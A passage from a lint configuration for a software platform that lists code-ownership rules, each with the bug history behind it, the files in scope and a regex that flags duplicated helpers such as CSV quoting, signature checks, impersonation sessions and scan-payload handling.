    // The formatter asked directly. The scan inbox's withTitle (inbox.ts) is
    // the one other composer and is not in scope by name; the Appearance
    // page previews the formats themselves on a sample, not a record.
    detect: /\bformatTitleVariants\s*\(/,
    use: "read `title` as served (the kernel composed it for this request); a row's forms are on `title_variants` beside it",
  },
  {
    kind: "owns",
    id: "scan:names-as-people",
    what: "whether two names name one PERSON (namesAgree) or one MAKER (brandsAgree): the surname shared and nothing else differing, erring toward asking",
    why:
      "the first comparator leaned toward 'same person' (any shared word, a four-letter prefix, initials dropped), so Amy Johnson agreed with John Smith " +
      "and A. Volkov with Sergei Volkov: a conflict suppressed with no hold, no sentence, no question (#3070, #3118); a local 'quick match' " +
      "written beside a route is exactly where that lean walks back in",
    owner: "packages/platform-contract/src/scan-evidence.ts",
    scope: [
      "packages/platform-contract/src/scan-triage.ts",
      "packages/platform-contract/src/display-identity.ts",
      "modules/core-scan/src/services/field-provenance.ts",
      "modules/core-scan/src/services/entity-match.ts",
      "modules/core-scan/src/services/matchmaker.ts",
      "modules/core-scan/src/services/enrich.ts",
      "modules/core-scan/src/services/enrich-photo.ts",
      "web/src/lib/scanCombine.ts",
      "web/src/pages/ScanInboxCard.tsx",
    ],
    // A comparator DEFINED for names, people or makers (a call to the owner's
    // is fine), or a Cyrillic-to-Latin table literal (the transliteration a
    // second copy would start by pasting).
    detect:
      /\bfunction\s+\w*(?:names?|authors?|creators?|persons?|people|makers?|brands?)(?:Agree|Match|Same|Equal|Alike)\w*\s*\(|\b(?:const|let)\s+\w*(?:names?|authors?|creators?|persons?|people|makers?|brands?)(?:Agree|Match|Same|Equal|Alike)\w*\s*=\s*(?:\(|async|function)|["']?[а-яё]["']?\s*:\s*["'][a-z]{1,4}["']\s*,\s*["']?[а-яё]["']?\s*:/i,
    use: "namesAgree(a, b) for people and brandsAgree(a, b) for makers, from @cobblr/platform-contract/scan-evidence",
  },
  {
    kind: "owns",
    id: "nav:hover-aware-open",
    what: "a menu that opens on hover and toggles on click: one rule for the click, since a click is a hover first",
    why:
      "the More navigation menu hand-rolled onMouseEnter to open and onClick to toggle over one open state; hover opened it as the " +
      "pointer arrived and the click a moment later shut it, so the first-time review and every automated browser saw a menu that " +
      "held nothing (#2797, 2026-09-12); after the fix nothing refused the next menu that did the same (#2923)",
    owner: "web/src/components/hover-aware-open.ts",
    scope: [
      "web/src/components/ModuleNav.tsx",
      "web/src/components/HeaderMenu.tsx",
      "web/src/components/UserMenu.tsx",
      "web/src/components/SidebarNav.tsx",
      "web/src/components/MobileNav.tsx",
      "web/src/components/CommandPalette.tsx",
      "web/src/components/Combobox.tsx",
      "packages/platform-web/src/EntityActionsBar.tsx",
    ],
    // A click handler that TOGGLES an open state ...
    detect: /onClick=\{[^}]*set\w*[Oo]pen\(\s*(?:\(?\s*\w+\s*\)?\s*=>\s*!\s*\w+|!\s*\w*[oO]pen\b)/,
    // ... in a file where a hover handler also opens one.
    also: /onMouseEnter=\{[^}]*(?:set\w*[Oo]pen\(\s*true|[oO]pen(?:Now|Menu)?\b)/,
    use: "useHoverAwareOpen() from web/src/components/hover-aware-open.ts: hoverOpen / hoverClose on the trigger, clickTrigger for the click",
  },
  {
    kind: "owns",
    id: "field-defs:roles-for-kind",
    what: "which field roles a kind wears in a workspace: read off the defs the record shows (its own, plus trait-scoped ones), never its base kind's",
    why:
      "the faces and actions resolvers each read module_field_defs rows for [kind, base] on their own; the Groceries bundle keeps a copy of its " +
      "food fields on the base kind, so every inventory instance in that workspace inherited expiry, turned perishable, and a Home Inventory " +
      "kettle offered Opened, Threw it out and Restock one from fields it did not have (#2849, 2026-09-13)",
    owner: "api/src/platform/field-defs.ts",
    scope: ["api/src/platform/faces.ts", "api/src/platform/actions.ts"],
    detect: /selectFrom\(\s*["']module_field_defs["']\s*\)/,
    use: "fieldRolesForKind(orgId, kind) from platform/field-defs.ts",
  },
  {
    kind: "owns",
    id: "impersonation:start",
    what: "starting a support ('View as') session: the member/admin/reason checks, the audit row, the activity-feed entry, the signed token",
    why:
      "there are two doors into this - the operator console over HTTP and the deploy box (view-as CLI) - and if either " +
      "re-implements the mint they drift; the copy that drifts is the one that quietly stops writing the activity-feed " +
      "entry, which is the whole reason impersonation is acceptable, and no test of the other door would catch it (2026-09-08)",
    owner: "api/src/platform/impersonation.ts",
    scope: ["api/src/routes/super-admin.ts", "api/src/cli/view-as.ts"],
    detect: /\.insertInto\(\s*["']impersonation_sessions["']/,
    use: "startImpersonation(input) from platform/impersonation.ts",
  },
  {
    kind: "owns",
    id: "activity:feed-verb",
    what: "the verb a feed row puts between who did it and what (\"created\", \"signed in\", \"ran an automation\")",
    why:
      "the dashboard's recent activity and the account's own log each kept a verb map, and they had drifted: only one " +
      "knew what an automation row says, so the same row read differently on two screens (found adding the trial carry's " +
      "row, 2026-09-22)",
    owner: "web/src/lib/activity-words.ts",
    scope: ["web/src/pages/Dashboard.tsx", "web/src/pages/MeActivityPage.tsx"],
    detect: /\bmoved_by_upgrade\s*:|\bpairing_created\s*:\s*["']linked["']/,
    use: "activityVerb(action) from lib/activity-words.ts",
  },
  {
    kind: "owns",
    id: "publish:does-this-path-ship",
    what: "the glob matcher that decides whether a path is in the public export (the manifest's include/exclude)",
    why:
      "the pre-commit guard carried its own copy of the export gate's matcher; the two agreed only by coincidence, and a " +
      "drift would let the pre-commit pass a path the export blocks or the reverse (#3421 survey, #3499)",
    owner: "scripts/publish/path-gate.mjs",
    scope: ["scripts/lint-public-clean.mjs", "scripts/publish/export-repo.mjs", "scripts/lint-public-readme-links.ts", "scripts/lint-dockerfile-copies-ship.ts"],
    detect: /function\s+globToRe\s*\(/,
    use: "compileGlobs / anyGlobMatch / shippedPaths from scripts/publish/path-gate.mjs",
  },
  {
    kind: "owns",
    id: "signature:ed25519-verify",
    what: "checking an ed25519 signature over bytes (the registry index, a module tarball, a file-preview renderer)",
    why:
      "four copies read a signature four ways (prefix stripped inside or by the caller; a malformed key false or a " +
      "throw that became a 500) and agreed only on what the registry writes today (#3421 survey, #3499). The image-build " +
      "installer keeps a copy it cannot avoid; scripts/signature-verdicts-agree.test.ts holds it to the same verdicts",
    owner: "packages/platform-contract/src/signature.ts",
    scope: ["api/src/routes/registry.ts", "api/src/routes/sandbox-install.ts", "modules/core-file-preview/src/api/renderers.ts"],
    detect: /\bcryptoVerify\s*\(|\bverify\s*\(\s*null\s*,/,
    use: "verifyEd25519(publicKeyB64, data, signature) from @cobblr/platform-contract/signature",
  },
  {
    kind: "owns",
    id: "feedback:card-post",
    what: "posting a feedback item's Discord card AND remembering its message id, so the same card can be edited as the item moves",
    why:
      "two places posted the card; one stored the id, one did not, and a Discord-origin ticket got a second, unlinked " +
      "'resolved' card hours later (2026-09-07). A post that forgets its id cannot be found again, and every later edit " +
      "silently falls back to a fresh card",
    owner: "api/src/routes/feedback-card-post.ts",
    scope: ["api/src/routes/feedback.ts", "api/src/routes/super-admin.ts", "api/src/routes/super-admin/*.ts", "api/src/routes/feedback-card.ts"],
    detect: /announce(ReturningMessage)?\(\s*["']feedback\.new["']/,
    use: "postFeedbackCard(feedbackId, payload) from routes/feedback-card-post.ts",
  },
  {
    kind: "owns",
    id: "feedback:a-follow-up-and-what-it-moves",
    what: "adding a reporter's words to their feedback item, with the reopen, the re-triage, the card and the time that go with them",
    why:
      "four doors wrote the thread and the status themselves and only the chat thread also moved the Discord card, so a " +
      "reporter answering 'it is still broken' in the app left the team's channel saying resolved",
    owner: "api/src/routes/feedback-follow-up.ts",
    scope: ["api/src/routes/feedback.ts", "api/src/routes/super-admin.ts", "api/src/routes/super-admin/*.ts"],
    detect: /status:\s*"in_progress"\s+as never/,
    use: "addFollowUp(item, entry, { reopen, retriage }) from routes/feedback-follow-up.ts",
  },
  {
    kind: "owns",
    id: "builds:a-stock-move-and-its-answer",
    what: "a stock move builds makes on its own account, with inventory's answer read",
    why:
      "inventory refuses with { ok: false } and fails by throwing; three call sites caught the throw, ignored the refusal and " +
      "went on to say the output had been added and the parts given back, so a build could use its parts and add nothing, in silence",
    owner: "modules/builds/src/api/stock-moves.ts",
    scope: ["modules/builds/src/api/*.ts"],
    detect: /"inventory:adjust-stock"/,
    use: "moveStock({ orgId, userId, partId, delta, reason, event }) from modules/builds/src/api/stock-moves.ts",
  },
  {
    kind: "owns",
    id: "web:hand-a-file-to-the-browser",
    what: "saving a Blob as a download: object URL, anchor, click, and revoking the URL only after the browser has had a chance to open it",
    why:
      "hand-rolled nine times, each with its own revoke timing and several revoking synchronously, which Safari can honour " +
      "before the download starts and quietly save nothing. The labels Save PNG path was the ninth copy (2026-09-07); a fix " +
      "to any of them had to be found and applied nine times",
    owner: "packages/platform-web/src/download-blob.ts",
    scope: [
      "web/src/components/ExportInboxModal.tsx",
      "web/src/components/BundleDetailModal.tsx",
      "web/src/pages/BundleComposerPage.tsx",
      "web/src/pages/OpenApiPage.tsx",
      "web/src/pages/BundlesPage.tsx",
      "web/src/pages/ApiRecipesPage.tsx",
      "web/src/pages/BackupPage.tsx",
      "modules/inventory/src/ui/api.ts",
      "modules/labels/src/ui/downloadPng.ts",
    ],
    detect: /\.download\s*=/,
    use: "downloadBlob(blob, filename) from @cobblr/platform-web",
  },
  {
    kind: "owns",
    id: "sandbox:whose-row-it-is",
    what:
      "deciding whether a sandbox's row is an example it came with or something the person made: examplesOf / " +
      "madeByThePerson in api/src/platform/trial-ledger.ts, and leaveOut in api/src/platform/take-provenance.ts",
    why:
      "the take decided by comparing each row's timestamp with the hand-over, and a row the platform wrote a moment " +
      "after it (a label code for a sample part) carried that part out as the person's own; the log says who made " +
      "a thing, a clock only says when",
    owner: "api/src/platform/trial-ledger.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.{ts,tsx}"],
    // Reading the hand-over instant to sort rows by it.
    detect: /\bhandedOverAt\(/,
    use: "examplesOf(orgId) / madeByThePerson(orgId) from api/src/platform/trial-ledger.ts",
    except: {
      "api/src/platform/try-sandbox-export.ts": "hands the line to the take, whose own rule (leaveOut) asks the log who made each row",
    },
  },
  {
    kind: "owns",
    id: "pdf:leaves-with-its-banner",
    what: "a PDF drawn from records leaves through platform().recordAccess.pdfLeaves, which puts a sensitivity label's banner on every page and logs it",
    why: "the insurance list and the production test certificate were each drawn and sent by their own module, so a labelled record left on paper with no banner and no line in the export log",
    owner: "modules/core-record-access/src/stamp.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\bPDFDocument\.create\(/,
    use: "platform().recordAccess.pdfLeaves(orgId, refs, pdf, { how }) where the bytes are sent or stored, then name the file here with where that is",
    except: {
      "modules/core-placement/src/api/insurance-list.ts": "leaves through pdfLeaves in its route, core-placement/src/api/index.ts",
      "modules/digifab/src/families/production/production-reports.ts": "leaves through pdfLeaves in exportProductionReport",
      "modules/digifab/src/large-format/document.ts": "leaves through pdfLeaves in createLargePrint",
      "modules/sales/src/document-pdf.ts": "leaves through pdfLeaves in its download route and in document-send.ts",
      "modules/labels/src/print/pdf.ts": "a sticker has no room for a strip: its caption opens with the label's name (sensitive-caption.ts), and the print is logged",
      "modules/accounting/src/bank-files/check-pdf.ts": "a bank reads a check's face, so it carries no banner; printChecks logs a labelled payee's check",
      "modules/accounting/src/statement-pdf.ts": "leaves through pdfLeaves in its route, accounting/src/api/open-items.ts",
      "modules/builds/src/traveler.ts": "leaves through pdfLeaves in travelerLeaves, the one way it is sent or printed",
      "modules/customer-material/src/packing-list.ts": "leaves through pdfLeaves in its route, customer-material/src/api/receipts.ts",
      "modules/quality/src/certificate-pdf.ts": "leaves through pdfLeaves in its route, quality/src/api/certificates.ts; the copy filed with the order is stamped as Files serves it",
      "modules/core-record-access/src/every-page-of-a-labelled-pdf-carries-its-banner.test.ts": "draws PDFs to stamp",
      "modules/digifab/src/large-format/a-pdf-cannot-understate-its-printed-width.test.ts": "draws PDFs to measure",
    },
  },
  {
    kind: "owns",
    id: "csv:a-spreadsheet-cell",
    what:
      "writing a CSV cell or file (quoting, the formula guard, line ends, the byte order mark): csvCell / toCsv / " +
      "csvDownloadHeaders in packages/platform-contract/src/csv.ts, and unguardCsvText to read a guarded cell back",
    why:
      "three exporters each kept their own cell writer and they drifted: one did not quote a carriage return, and none " +
      "guarded a record named like =HYPERLINK(...), which a spreadsheet runs as a formula when the export is opened",
    owner: "packages/platform-contract/src/csv.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.{ts,tsx}", "web/src/**/*.{ts,tsx}", "packages/*/src/**/*.{ts,tsx}"],
    // A hand-rolled CSV quote: doubling the quotes inside a cell.
    detect: /replace\(\/"\/g,\s*['"`]""['"`]\)/,
    use: 'csvCell(value) / toCsv(header, rows) from "@cobblr/platform-contract/csv"',
    except: {
      "api/src/sandbox/module-role.ts": "quotes a Postgres identifier (a role name), not a spreadsheet cell",
      "api/src/platform/record-access-sql.ts": "quotes a Postgres identifier (a table or column name), not a spreadsheet cell",
    },
  },
  {
    kind: "owns",
    id: "scan:picture-options-pool",
    what: "the ladder for a web picture: library first for fresh things, the engine one ask at a time, the shop-less retry, the library when the engine refuses, and the refusal reported",
    why:
      "three surfaces searched on their own (the catalog tile, the entity picker, the inbox card's strip). The picker " +
      "got the second source and the honest 'not answering' flag; the inbox card kept calling the engine alone and " +
      "folding every failure into an empty list, so it said nothing found for \"Apple Cider\" under a catalog tile the " +
      "library had just filled with two glasses of it (2026-09-07). Any surface that reaches the engine or the library " +
      "directly is the next one to drift",
    owner: "modules/core-scan/src/services/picture-options.ts",
    scope: [
      "modules/core-scan/src/api/entity-image.ts",
      "modules/core-scan/src/api/inbox.ts",
      "modules/core-scan/src/api/inbox/*.ts",
      "modules/core-scan/src/services/enrich-photo.ts",
      "modules/core-scan/src/services/enrich.ts",
      "modules/core-scan/src/services/auto-rank.ts",
      "modules/core-scan/src/services/entity-image.ts",
      "modules/core-scan/src/services/pictures-sweeper.ts",
      "modules/core-scan/src/services/barcode-websearch.ts",
    ],
    detect: /\b(searchImages|searchCommonsImages)\s*\(/,
    use: "pictureOptions({ query, name, plainQuery, brand, color, fresh, limit }) from services/picture-options.ts, and pass its throttled flag through to the strip",
  },
  {
    kind: "owns",
    id: "scan:target-from-kind",
    what: "turning a kind (a module's kind, or an instance kind like groceries:item) into a scan target: the module's scannable plus the instance it names",
    why:
      "scannability is registered per MODULE kind and a tracked match is reported under the kind it lives in, so a route " +
      "that looked the request's kind up directly answered 'groceries:item is not a scan target' on every re-buy button " +
      "(2026-09-12). Confirm had grown its own fallback for the same miss in June and attach never did; a third spelling " +
      "sat in the matcher. And the LIST has the same blind spot the other way: listScannable() is the registry of BASE " +
      "kinds, so a walk over it to read records saw no grocery and no yarn and looked like it worked, in the sibling tier, " +
      "the Organize plan, the bin census and the per-kind duplicates door (#3132), after a comment in one of them had " +
      "said exactly that. Only the owner asks the kernel's scannable registry, whatever the argument is called",
    owner: "modules/core-scan/src/services/scan-target.ts",
    scope: [
      "modules/core-scan/src/api/inbox.ts",
      "modules/core-scan/src/api/inbox/*.ts",
      "modules/core-scan/src/api/duplicates.ts",
      "modules/core-scan/src/api/entity-image.ts",
      "modules/core-scan/src/api/organize.ts",
      "modules/core-scan/src/services/entity-match.ts",
      "modules/core-scan/src/services/matchmaker.ts",
      "modules/core-scan/src/services/suggest-location.ts",
      "modules/core-scan/src/services/organize-plan.ts",
      "modules/core-scan/src/services/putaway-route.ts",
      "modules/core-scan/src/services/reroute-keyword-rows.ts",
    ],
    detect: /\b(getScannable(ForModule)?|listScannable(ForOrg)?)\s*\(/,
    use:
      "scanTargetOf(orgId, kind, instance?, module?) for a request's kind, scanTargetOfRecord({ kind, module_name }) for a registry record, " +
      "scanTargetsForOrg(orgId) to walk the kinds that hold records in a workspace, scanTargetsRegistered() for the module-level list; all from services/scan-target.ts",
  },
  {
    kind: "owns",
    id: "scan:quantity-through-the-door",
    what: "moving a scannable record's count from a scan route: the kind's adjust action (its lots, floor and ledger) when it declares one, else its module route; and the one count a create starts with",
    why:
      "a scan attach bumped the count with a PATCH of the quantity field, a bare number: the milk you just scanned kept last week's " +
      "dates and no lot was started, while a check-off on the same record dated a fresh one (2026-09-12). The bin adjust and the " +
      "undo had their own PATCH too. A quantity key spelled in a scan route is the next path back to the bare write",
    owner: "modules/core-scan/src/services/scan-target.ts",
    scope: ["modules/core-scan/src/api/inbox.ts", "modules/core-scan/src/api/inbox/*.ts", "modules/core-scan/src/api/putaway.ts", "modules/core-scan/src/services/autofile.ts"],
    detect: /\[[^\]\n]*(qty(_f|F)ield|\bfield)[^\]\n]*\]\s*[:=]/,
    use: "moveQuantity(orgId, target, entity, delta, { restock, reason, source, door, current }) and startingCount(scannable, qty) from services/scan-target.ts",
  },
  {
    kind: "owns",
    id: "scan:payload-classifier",
    what: "what a scan payload IS (a Cobblr label, a retail code, another symbol, a web link, words) and so where it goes",
    why:
      "three doors take a payload (the lens, the typed field beside it, the inbox's paste box, plus a hardware wedge) " +
      "and each read it its own way: the camera routed a Cobblr label URL to the place, the typed field posted the " +
      "same URL as a barcode and made a pending item named 'Cobblr' (the 2026-09-13 review, #2850)",
    owner: "web/src/lib/scanPayload.ts",
    scope: [
      "web/src/pages/ScanCameraPage.tsx",
      "web/src/pages/ScanPage.tsx",
      "web/src/pages/ScanInboxCard.tsx",
      "web/src/pages/omniIntake.ts",
      "web/src/pages/ScanResultModal.tsx",
      "web/src/pages/ScanCaptureDrawer.tsx",
      "web/src/components/ManualScanField.tsx",
      "web/src/components/GlobalScanWedge.tsx",
      "web/src/components/LiveSortSheet.tsx",
    ],
    detect: /qrTokenFromUrl\(|isGenericLink\(|\^\\d\{8,14\}\$/,
    use: "classifyScanPayload(raw) / typedVerdict(raw) from lib/scanPayload.ts",
  },
  {
    kind: "owns",
    id: "photo:add-to-record",
    what: "letting a person add a photo to something: usePhotoPick in packages/platform-web/src/photo-capture.tsx, which opens the app's camera on a phone and the file picker elsewhere",
    why:
      "every record surface hand-rolled <input type=file accept=\"image/*\">, which on a phone is the OS chooser, library first, " +
      "a detour away from the thing in front of you and past the app's own camera (#4140, the #4115 audit)",
    owner: "packages/platform-web/src/photo-capture.tsx",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /accept=["']image\/\*["']/,
    use: "usePhotoPick(onFiles, { title, label, multiple?, camera? }) from @cobblr/platform-web: call pick() from your button and render input once; camera: false for a picture that is not a photo of the thing (a catalog image, a screenshot)",
    except: {
      "web/src/components/FeedbackWidget.tsx": "attaches a screenshot of the app to a report; the library is the right first choice",
      "web/src/components/ThemeEditor.tsx": "a workspace logo is a file you already have, never a photo taken now",
      "web/src/pages/ScanCameraPage.tsx": "the camera page's hidden test door, used by the e2e suite to feed a picture without a camera",
    },
  },
  {
    kind: "owns",
    id: "scan:repurchase-answers",
    what: "the three answers to 'you already have one of these': Replaced the one that ran out / +N, still had some / Old one went bad, and which of them leads",
    why:
      "two surfaces show a tracked match (the closed inbox card's line and the open card's banner) and each drew its " +
      "own buttons. Within a day of the banner gaining the three answers, the card still showed the retired 'this buy " +
      "was' chips and a bare '+1 to it' (2026-09-09); the answer a person needed most was on the surface they open least",
    owner: "web/src/components/RepurchaseControls.tsx",
    scope: [
      "web/src/components/TrackedMatchBanner.tsx",
      "web/src/pages/ScanPage.tsx",
      "web/src/pages/ScanInboxCard.tsx",
      "web/src/pages/ScanResultModal.tsx",
      "web/src/pages/ScanCaptureDrawer.tsx",
    ],
    detect: /Replaced the one that ran out|still had some|Old one went bad|This buy was|mode:\s*["']replace["']/,
    use: "<RepurchaseAnswers itemId match quantity onDone /> from components/RepurchaseControls.tsx",
  },
  {
    kind: "owns",
    id: "scan:tracked-match-nudges",
    what: "the two things to say while a scan and the record it matched are both in view: it is filed in the wrong list, it has no picture yet",
    why:
      "the nudges shipped in the banner only, so the closed card, the surface people act from, never offered the move " +
      "or the picture; a second hand-drawn copy would drift the way the answers did (2026-09-09)",
    owner: "web/src/components/TrackedMatchNudges.tsx",
    scope: [
      "web/src/components/TrackedMatchBanner.tsx",
      "web/src/components/RepurchaseControls.tsx",
      "web/src/pages/ScanPage.tsx",
      "web/src/pages/ScanInboxCard.tsx",
      "web/src/pages/ScanResultModal.tsx",
    ],
    detect: /Move it to \{|Use this scan|listMismatch\(|pictureOffer\(/,
    use: "<TrackedMatchNudges item match /> from components/TrackedMatchNudges.tsx",
  },
  {
    kind: "requires-prop",
    id: "picture-strip:reports-the-wall",
    what: "telling a pre-fetched ImageSearchPicker whether the engine refused",
    why:
      "a strip not told it can only say 'nothing found', which is a claim about the product; the inbox card said exactly " +
      "that under a tile the library had just filled (2026-09-07)",
    component: "ImageSearchPicker",
    required: ["throttled"],
    scope: ["web/src/pages/ScanInboxCard.tsx"],
  },
  {
    kind: "owns",
    id: "clipboard:image-reader",
    what: "reading the image files off a pasted clipboard",
    why:
      "there were four hand-rolled copies and three different answers. Two read only clipboardData.items, one read " +
      "only .files, and which list a browser fills depends on the browser and on whether the picture was copied from " +
      "a page or from a file manager - so on the wrong pairing the paste was dropped with no error, no toast and " +
      "nothing in the console, which is indistinguishable from the feature not existing (2026-09-03). A paste that " +
      "silently does nothing is the one bug a person cannot report usefully, so the reading of it has one owner that " +
      "checks both lists and is tested against both",
    owner: "web/src/components/pastedImage.ts",
    scope: [
      "web/src/components/EntityAttachments.tsx",
      "web/src/components/FeedbackWidget.tsx",
      "web/src/components/ImageLightbox.tsx",
      "web/src/components/ImageSearchPicker.tsx",
      "web/src/pages/omniIntake.ts",
      "web/src/pages/ScanPage.tsx",
      "web/src/pages/ScanInboxCard.tsx",
    ],
    detect: /clipboardData\s*[?.]*\.\s*(items|files)\b/,
    use: "clipboardImageFiles(e.clipboardData) from pastedImage.ts, or readPastedImage(payloadFromClipboard(...)) when an address counts too",
  },
  {
    kind: "owns",
    id: "browser:local-network-door",
    what: "reaching an address on the visitor's own machine from the browser",
    why:
      "the Live box polls the local print bridge on 127.0.0.1 and is passed a poll interval of 0 while closed - its call " +
      "site says a closed box has no reason to be asking anything - and the hook did one read BEFORE it consulted the " +
      "interval. One request, but that box follows you across every page, so it was every visitor on their first screen: " +
      "a browser that gates local network access asked strangers whether the site could reach other apps on their device " +
      "before they had clicked anything (2026-08-29). These three files exist to talk to local hardware, so a raw fetch " +
      "here is exactly how the next one gets added without a gate",
    owner: "packages/platform-web/src/local-network.ts",
    scope: [
      "packages/platform-web/src/bridge-printer.ts",
      "packages/platform-web/src/bridge-live.ts",
      "web/src/components/DesktopAppCard.tsx",
    ],
    detect: /(?<!local)(?<![.\w])fetch\s*\(/,
    use: "localFetch() from local-network.ts, which refuses until somebody has asked for something on this machine",
  },
  {
    kind: "owns",
    id: "edge:channel-key",
    what: "how a bridge is addressed: the edge channel key (`<orgId>`, `<orgId>::<name>`, or the owner's user id) and the bridge name inside it",
    why:
      "seven files derived the key, each with its own idea of the name: the receiving doors capped it at 60 characters, core-print trimmed it and " +
      "did not cap, the rest did neither. A bridge whose name ran past 60 or carried a space registered on one key and was sent to on another, and " +
      "a send to a channel nobody holds reads exactly like a bridge that is offline (#3499)",
    owner: "packages/platform-contract/src/edge-channel.ts",
    scope: [
      "api/src/platform/edge.ts",
      "api/src/routes/edge.ts",
      "modules/digifab/src/jobs-core.ts",
      "modules/digifab/src/api/edge-relay.ts",
      "modules/core-print/src/edge.ts",
      "modules/core-integrations/src/sync/edge-fetch.ts",
      "modules/core-ai/src/providers/edge-transit.ts",
      "modules/core-shipments/src/drivers/edge-transit.ts",
      "modules/core-shipments/src/drivers/connection.ts",
      "api/src/platform/user-credentials.ts",
    ],
    // A key built by hand (`${org}::${name}`), a bridge name cut by hand, or a
    // transit setting read by hand.
    detect: /::\$\{|\.slice\(0,\s*60\)|\.slice\((?:7|"bridge:"\.length)\)|\.startsWith\(\s*["']bridge/,
    use: 'import { edgeChannelKey, edgeBridgeName, edgeTransit, edgeRouteKey } from "@cobblr/platform-contract/edge-channel"',
  },
  {
    kind: "owns",
    id: "sandbox:countdown-mount",
    what: "mounting the sandbox countdown bar and its Keep this workspace button",
    why:
      "it was mounted in AppLayout's sidebar foot, which only renders in full-sidebar mode. In the default top-nav " +
      "layout it never mounted at all, so a visitor on a workspace that deletes itself in an hour saw no clock and had " +
      "no way to keep it, and the whole thing simply vanished with their work in it (found 2026-08-29 by looking at " +
      "the screenshot). The bar portals to <body>, so its place in the tree decides nothing except WHETHER it mounts - " +
      "which is exactly why putting it inside a layout branch is silently wrong rather than visibly wrong",
    owner: "web/src/App.tsx",
    scope: ["web/src/components/AppLayout.tsx"],
    detect: /<SandboxBar\b/,
    use: "leave it at the app root in App.tsx, where it mounts in every nav mode",
  },
  {
    kind: "owns",
    id: "cadence:ledger-write",
    what: "appending a fact to the cadence ledger, including the baseKindOf normalisation on write",
    why:
      "three doors wrote core_cadence_events and only one normalised the kind. The HTTP route called baseKindOf; the " +
      "record-event action handler inserted entity.kind raw, so a wire or an AI invocation filed a skinned instance " +
      "('tea:item') under a different identity than a scan of the same item ('inventory:part') - one item, two histories, " +
      "and every reader got whichever half it asked for. That is the exact split ledger the route's own comment was " +
      "written to prevent, reintroduced through a door added later (found 2026-08-27). A fourth door would do it again",
    owner: "modules/core-cadence/src/record.ts",
    scope: ["modules/core-cadence/src/api/index.ts", "modules/core-cadence/src/api/action-handlers.ts"],
    detect: /insertInto\(\s*["'`]core_cadence_events["'`]\s*\)/,
    use: "recordCadenceEvent(orgId, userId, observation) from core-cadence's record.ts",
  },
  {
    kind: "owns",
    id: "entities:list-text-search",
    what: "the where clause a list resolver builds for `q`: case-insensitive substring over every text column the kind carries",
    why:
      "every module hand-rolled it and each chose its own columns - machines matched the name only, sales the name only, " +
      "tags the name, purchase lines the description. To a person 'the Bambu one' is a manufacturer and 'my deltas' a type, " +
      "and to the assistant q is a text search, so a name-only resolver answered 'you have no Bambu' about a workspace with " +
      "one (2026-08-27). The clause is identical everywhere; only the column list belongs to the module",
    owner: "packages/platform-contract/src/text-search.ts",
    // Every module file, not only its resolver: the inventory parts list and
    // the orders list each hand-rolled their own search beside a resolver
    // that used this, so the list a part lives in missed a barcode Search
    // found (#7818, #7929).
    scope: ["modules/*/src/**/*.ts"],
    // A hand-rolled like: lower(<col>) like <needle>, in either the builder or
    // raw-sql spelling, or a needle built for one (likeNeedle). And ilike, in
    // either spelling: the Customers, Orders and Knowledge lists each read q
    // as one phrase through ilike, beside resolvers that used this, so
    // "Okafor Ada" found Ada Okafor in Search and nothing in the list (#7921
    // class 9).
    detect: /eb\.fn\(\s*["']lower["'][^\n]*["']like["']|lower\([a-z_.>'"-]+\)\s+like|\blikeNeedle\(|["']ilike["']|\bilike\s+\$\{/i,
    use: "textSearchWhere(eb, query.q, { text: [...], json: [...] }) from @cobblr/platform-contract",
    except: {
      "modules/core-catalogs/src/api/catalogs.ts": "a catalog's own lookup by an entry's title or id, the picker's typeahead over reference data; its records' search is the resolver's",
      "modules/projects/src/api/pattern-text.ts": "one extra column beside the project's search (its pattern PDF's text, in its own table), shaped to that column's trigram index",
      "modules/core-discussion/src/api/conversations.ts": "searches what was said: comment bodies in their own table, joined per conversation, not a column of the record listed",
      "modules/inventory/src/api/part-query.ts": "a view's contains and does-not-contain filter on one named field, not q (its q search is textSearchWhere's, through applyPartSearch)",
      "modules/digifab/src/families/production/production-actions.ts": "a test run's plan name is a value inside its plan json (plan->>'name'), an expression the helper's column list cannot name",
    },
  },
  {
    kind: "owns",
    id: "inventory:on-hand",
    what: "what is on hand, the figure every low-stock judgement and Available compare: the unopened count plus each open unit still holding something",
    why:
      "the parts list counted an open skein as yarn you have while a place's stock view, its holdings rows and a family's things judged " +
      "low on the bare count, so one yarn read low in one screen and fine in the next (#7921 class 6). The rule lives in on-hand.ts; " +
      "every reader hands isLowStock what onHandCount says",
    owner: "modules/inventory/src/on-hand.ts",
    scope: ["modules/inventory/src/**/*.ts"],
    // An on-hand read straight off the count: onHand: qty, onHand: Number(r.qty).
    detect: /\bonHand:\s*(?:Number\()?[\w.]*\bqty\b/,
    use: "onHand: onHandCount(qty, openUnits) from modules/inventory/src/on-hand.ts (openUnitsFor reads a page's open units in one query)",
  },
  {
    kind: "owns",
    id: "entities:metadata-write-shape",
    what: "how a record write reaches its `metadata` bag: unknown keys lifted in, server-managed keys kept, the bag read back from an object or a jsonb string",
    why:
      "six modules and two kernel files each carried a copy of routeUnknownToMetadata / preserveServerManaged / coerceMetadata, identical " +
      "only by care: the purchases copy's header promised to share it once a shared package existed, and the contract has been that package " +
      "for a long time (#3499)",
    owner: "packages/platform-contract/src/entity-metadata.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /\bfunction\s+(?:routeUnknownToMetadata|preserveServerManaged|coerceMetadata)\b/,
    use: 'import { routeUnknownToMetadata, preserveServerManaged, coerceMetadata } from "@cobblr/platform-contract/entity-metadata"',
  },
  {
    kind: "owns",
    id: "instances:request-instance",
    what: "which instance a module request is for: the one resolveInstance stamped, else the module's own name (the column default)",
    why:
      "seven modules cast the request to read `instance` themselves; one that fell back to anything but its column default would read the " +
      "default instance's rows as another's, or none (#3499)",
    owner: "packages/platform-contract/src/request-instance.ts",
    scope: ["modules/*/src/**/*.ts"],
    detect: /\{\s*instance\?:\s*string\s*\}\s*\)\s*\.instance\b/,
    use: 'import { requestInstance } from "@cobblr/platform-contract/request-instance"; instanceOf(req) = requestInstance(req, "<module>")',
  },
  {
    kind: "owns",
    id: "connections:unverified-refusal",
    what: "the 409 a key-saving door answers when the probe rejected the key, or could not settle a replacement, and the person has not said save it anyway",
    why:
      "the personal-connection door and the workspace AI-provider door each built the refusal, and the settings panel reads its codes " +
